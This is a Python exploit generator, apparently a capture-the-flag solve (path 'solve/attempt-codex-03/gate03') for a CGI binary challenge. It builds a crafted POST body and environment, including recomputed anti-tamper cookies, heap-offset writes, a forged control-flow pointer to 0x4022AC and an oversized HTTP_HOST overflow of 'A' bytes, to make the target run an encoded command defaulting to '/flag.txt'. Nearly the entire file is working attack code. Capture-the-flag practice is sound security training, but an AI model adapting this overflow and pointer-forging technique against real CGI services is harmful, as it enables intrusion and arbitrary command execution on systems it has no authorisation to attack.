#!/usr/bin/env python3
import os
import struct
from pathlib import Path


OUT = Path("solve/attempt-codex-03/gate03")
MASK = 0xFFFFFFFFFFFFFFFF
U32 = 0xFFFFFFFF


def u64(x):
    return x & MASK


def u32(x):
    return x & U32


def rol64(x, n):
    n &= 63
    return u64((x << n) | (x >> (64 - n)))


def ror64(x, n):
    n &= 63
    return u64((x >> n) | (x << (64 - n)))


def mix64(x):
    x = u64(x)
    x = u64((x ^ (x >> 30)) * 0xBF58476D1CE4E5B9)
    x = u64((x ^ (x >> 27)) * 0x94D049BB133111EB)
    return u64(x ^ (x >> 31))


def tag32(s: bytes) -> int:
    h = 0x811C9DC5
    for b in s:
        h = u32((h ^ b) * 0x1000193)
    return h


def marker_cookie(h0c, h10, h14):
    x = ((h10 << 9) ^ (h14 << 21) ^ h0c ^ 0x434F555249455237) & MASK
    x = u64(x * 0x9E3779B97F4A7C15)
    x = rol64(x, (h14 & 0x0F) + 7)
    return x ^ 0xA24BAED4963EE407


def jmp_key(h10, h14, seed):
    x = ((h14 << 11) ^ (h10 << 47) ^ seed ^ 0x6A73696D705F6275) & MASK
    return mix64(x)


def heap_layout_slot(h0c, h10, h14, content_len):
    x = ((h14 << 32) ^ (h10 << 7) ^ u64(content_len * 0x9E3779B97F4A7C15) ^ (h0c << 19) ^ 0x6C61796F75745F30)
    return mix64(x) & 3


def heap_layout_slide(h0c, h10, h14, seed, content_len):
    x = u64(content_len * 0xD6E8FEB86659FD93)
    x ^= seed
    x ^= marker_cookie(h0c, h10, h14)
    y = x ^ ((h14 << 23) & MASK) ^ ((h10 << 51) & MASK) ^ 0x736C6964655F3130
    return (mix64(y) % 3) * 8


def copy_extra(h10, h14):
    ecx = u32(h14 ^ u32(h10 * 0x45D9F3B))
    eax = ecx ^ 0x6A09E667
    eax = u32(eax ^ (eax >> 16))
    eax = u32(eax * 0x7FEB352D)
    eax = u32(eax ^ (eax >> 15))
    return eax & 7


def tape_stream(h0c, h10, h14, seed, idx, n):
    x = u64(h10 << 19)
    x ^= idx
    x ^= n << 7
    x ^= rol64(seed, (idx & 0x0F) + 3)
    x ^= h14 << 32
    x ^= 0x544150455F4C4F47
    x = u64(x + u64(idx * 0x9E3779B97F4A7C15))
    x = u64(x + marker_cookie(h0c, h10, h14))
    x = mix64(x)
    return u32(x ^ (x >> 17) ^ (x >> 41))


def make_courier_head():
    lines = [b"GET / HTTP/1.1", b"-tveemh: LSYMm."]
    lines.extend([b"l: x" for _ in range(30)])
    lines.append(b"Z")
    return b"\r\n".join(lines)


def shell_ansi_quote(value: str) -> str:
    out = "$'"
    for ch in value:
        o = ord(ch)
        if ch == "\\":
            out += "\\\\"
        elif ch == "'":
            out += "\\'"
        elif ch == "\n":
            out += "\\n"
        elif ch == "\r":
            out += "\\r"
        elif 32 <= o <= 126:
            out += ch
        else:
            out += f"\\x{o:02x}"
    return out + "'"


def write_at_heap(body, copy_off, heap_off, data):
    pos = heap_off - copy_off
    if pos < 0 or pos + len(data) > len(body):
        raise ValueError(f"heap write {heap_off:#x} -> body {pos:#x} len={len(data)} outside {len(body):#x}")
    body[pos:pos + len(data)] = data
    return pos


def build(command=b"/flag.txt", content_length=0x240, path_info=None, courier_head=None):
    path_info = path_info or b"/YcGmCHk-vy"
    courier_head = courier_head or make_courier_head()
    h0c = 0x11
    h10 = 29
    h14 = tag32(courier_head)
    seed = mix64((h0c << 44) ^ (h10 << 19) ^ 0x484570243E202F2C)
    slide = heap_layout_slide(h0c, h10, h14, seed, content_length)
    extra = copy_extra(h10, h14)
    copy_off = int(os.environ.get("FORCE_COPY_OFF", str(slide + extra)), 0)
    slot = int(os.environ.get("FORCE_STAGE_SLOT", str(heap_layout_slot(h0c, h10, h14, content_length))), 0)
    stage_slide = int(os.environ.get("FORCE_STAGE_SLIDE", str(slide)), 0)
    mark = marker_cookie(h0c, h10, h14)
    key = jmp_key(h10, h14, seed)
    hcookie = ((content_length << 7) ^ seed ^ 0x5353495F504F5354) & 0xFFFFFFFFFFFF

    body = bytearray(content_length)

    # host_body_chain_ok fields in the raw POST body.
    struct.pack_into("<Q", body, 0x49, 0x58)
    struct.pack_into("<Q", body, 0x58, 0x58)
    struct.pack_into("<Q", body, 0x80, key ^ 0x9C8E949AA062989E)
    struct.pack_into("<Q", body, 0x88, key ^ 0x01A00000)
    low = (seed & U32) ^ (mark & U32)
    struct.pack_into("<Q", body, 0x90, rol64(low, 0x11) ^ key)
    struct.pack_into("<Q", body, 0xD0, 0xF8)
    struct.pack_into("<Q", body, 0xD8, int.from_bytes(b"GILA_TER", "little"))
    struct.pack_into("<Q", body, 0xE0, int.from_bytes(b"1_METSYS", "little"))

    stage_mix = mix64(
        ((h14 << 32) & MASK)
        ^ ((h10 << 23) & MASK)
        ^ ((slot << 57) & MASK)
        ^ u64(content_length * 0x94D049BB133111EB)
        ^ ((stage_slide << 48) & MASK)
        ^ (seed ^ mark)
        ^ 0x7072656C75646531
    )
    write_at_heap(body, copy_off, 0x107, struct.pack("<Q", stage_mix ^ 0x535441474532))
    stage_dword = ror64(((h14 << 17) & MASK) ^ stage_mix, (h10 & 7) + 5) & U32
    write_at_heap(body, copy_off, 0x10F, struct.pack("<I", stage_dword))
    stage_word = (rol64(stage_mix, h0c + 3) ^ content_length ^ 0x6D5A) & 0xFFFF
    write_at_heap(body, copy_off, 0x113, struct.pack("<H", stage_word))
    stage_bytes = bytearray()
    for i in range(0x11):
        v = mix64(u64(0x9E3779B97F4A7C15 * i) + stage_mix)
        b = (v ^ (9 * i + 0x31) ^ (content_length >> (i & 7)) ^ (h14 >> ((i & 3) * 8))) & 0xFF
        stage_bytes.append(b)
    write_at_heap(body, copy_off, 0x115, stage_bytes)

    cache_marker = mix64(
        ((h14 << 33) & MASK)
        ^ ((h10 << 48) & MASK)
        ^ ((slot << 12) & MASK)
        ^ u64(content_length * 0xA24BAED4963EE407)
        ^ ((stage_slide << 56) & MASK)
        ^ (seed ^ mark)
        ^ 0x7463616368655F31
    )
    write_at_heap(body, copy_off, 0x126, struct.pack("<Q", cache_marker))

    n = len(command)
    initial = (u32(h14 ^ u32(h10 * 0x45D9F3B)) ^ n ^ 0x811C9DC5) & U32
    acc = initial
    tape_bytes = bytearray()
    for i, desired in enumerate(command):
        t = tape_stream(h0c, h10, h14, seed, i, n) & 0xFF
        b = (desired ^ ((0x17 * i - 0x59) & 0xFF) ^ t) & 0xFF
        tape_bytes.append(b)
        acc = u32(((b + t) ^ acc) * 0x1000193)
        acc = u32(acc ^ (acc >> 13))
    target_hash = u32(acc ^ 0x6D2B79F5)

    final_mix = mix64(
        mark
        ^ ((h14 << 28) & MASK)
        ^ ((target_hash << 17) & MASK)
        ^ ((n << 49) & MASK)
        ^ u64(content_length * 0xD6E8FEB86659FD93)
        ^ rol64(seed, 9)
        ^ 0xFEEDFACE43474931
    )
    ptr_target = 0x4022AC
    cl = ((target_hash ^ n ^ h14 ^ (seed & U32)) & 0x1F) + 0x0D
    before_ror = rol64(ptr_target ^ final_mix, cl)
    pre_add = u64(before_ror - 0xE9A9984E61C88607)
    qword14e = pre_add ^ ror64(final_mix, 0x11)

    write_at_heap(body, copy_off, 0x13E, struct.pack("<I", n))
    write_at_heap(body, copy_off, 0x142, struct.pack("<I", target_hash))
    write_at_heap(body, copy_off, 0x146, struct.pack("<Q", mark))
    write_at_heap(body, copy_off, 0x14E, struct.pack("<Q", qword14e))
    write_at_heap(body, copy_off, 0x156, bytes(tape_bytes))

    # Recompute stage env now that raw body fields are final.
    def q(off):
        return struct.unpack_from("<Q", body, off)[0]

    stage_env = mix64(
        rol64(q(0x80), 7)
        ^ content_length
        ^ ((tag32(path_info) << 29) & MASK)
        ^ rol64(q(0x88), 19)
        ^ rol64(q(0x90), 31)
        ^ u64(0x9E3779B97F4A7C15 * q(0xD0))
        ^ u64(q(0xE0) + q(0xD8))
        ^ hcookie
        ^ ((tag32(courier_head) << 17) & MASK)
        ^ 0x737461636B5F7373
    )
    env = {
        "PATH_INFO": path_info.decode(),
        "CONTENT_LENGTH": str(content_length),
        "HTTP_HOST": ("A" * 0x558) + f"{hcookie:012x}:7000",
        "CGI_STACK_STAGE": f"{stage_env:016x}",
        "COURIER_HEAD": courier_head.decode("latin1"),
    }
    summary = {
        "content_length": content_length,
        "copy_off": copy_off,
        "slide": slide,
        "stage_slide": stage_slide,
        "extra": extra,
        "slot": slot,
        "h0c": h0c,
        "h10": h10,
        "h14": f"{h14:08x}",
        "seed": f"{seed:016x}",
        "mark": f"{mark:016x}",
        "stage_mix": f"{stage_mix:016x}",
        "cache_marker": f"{cache_marker:016x}",
        "n": n,
        "target_hash": f"{target_hash:08x}",
        "final_mix": f"{final_mix:016x}",
        "qword14e": f"{qword14e:016x}",
        "ptr_target": f"{ptr_target:016x}",
        "cl": cl,
        "command": command.decode(),
        "stage_env": f"{stage_env:016x}",
        "host_cookie": f"{hcookie:012x}",
    }
    return body, env, summary


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    cmd = os.environ.get("CMD", "/flag.txt").encode()
    content_length = int(os.environ.get("CONTENT_LENGTH_ACTUAL", "0x240"), 0)
    path_info = os.environ.get("PATH_INFO_ACTUAL", "/YcGmCHk-vy").encode()
    head_file = os.environ.get("COURIER_HEAD_FILE")
    courier_head = Path(head_file).read_bytes() if head_file else None
    body, env, summary = build(cmd, content_length, path_info=path_info, courier_head=courier_head)
    (OUT / "body.bin").write_bytes(body)
    (OUT / "courier_head.bin").write_bytes(env["COURIER_HEAD"].encode("latin1"))
    exports = [f"export {k}={shell_ansi_quote(v)}" for k, v in env.items()]
    (OUT / "env.sh").write_text("\n".join(exports) + "\n")
    (OUT / "summary.txt").write_text("\n".join(f"{k}={v}" for k, v in summary.items()) + "\n")
    print("\n".join(f"{k}={v}" for k, v in summary.items()))
    print(OUT / "body.bin")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
